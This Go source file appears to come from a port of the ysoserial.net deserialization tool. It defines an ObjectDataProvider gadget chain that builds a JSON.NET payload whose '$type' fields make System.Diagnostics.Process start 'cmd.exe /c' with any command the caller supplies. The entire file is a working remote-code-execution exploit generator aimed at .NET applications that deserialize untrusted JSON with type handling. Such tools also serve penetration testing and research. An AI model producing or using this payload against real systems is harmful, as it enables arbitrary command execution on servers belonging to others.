package gadgetchains

import "github.com/esonhugh/ysoysoserial.net/dotnet/types"

type ObjectDataProvider struct {
	*types.SerializedStream
}

func (g *ObjectDataProvider) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *ObjectDataProvider) Generate(cmd string) (ISerializedStream, error) {
	// ObjectDataProvider is used for JSON.NET formatter
	// It returns a special object that implements ISerializedStream but contains JSON structure
	obj := &ObjectDataProviderObject{
		Type:       "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
		MethodName: "Start",
		MethodParameters: &struct {
			Type   string   `json:"$type"`
			Values []string `json:"$values"`
		}{
			Type:   "System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
			Values: []string{"cmd.exe", "/c " + cmd},
		},
		ObjectInstance: &struct {
			Type string `json:"$type"`
		}{
			Type: "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
		},
	}
	return obj, nil
}

type ObjectDataProviderObject struct {
	*types.SerializedStream
	Type             string `json:"$type"`
	MethodName       string `json:"MethodName"`
	MethodParameters *struct {
		Type   string   `json:"$type"`
		Values []string `json:"$values"`
	} `json:"MethodParameters"`
	ObjectInstance *struct {
		Type string `json:"$type"`
	} `json:"ObjectInstance"`
}

func (o *ObjectDataProviderObject) GetStream() *types.SerializedStream {
	return o.SerializedStream
}
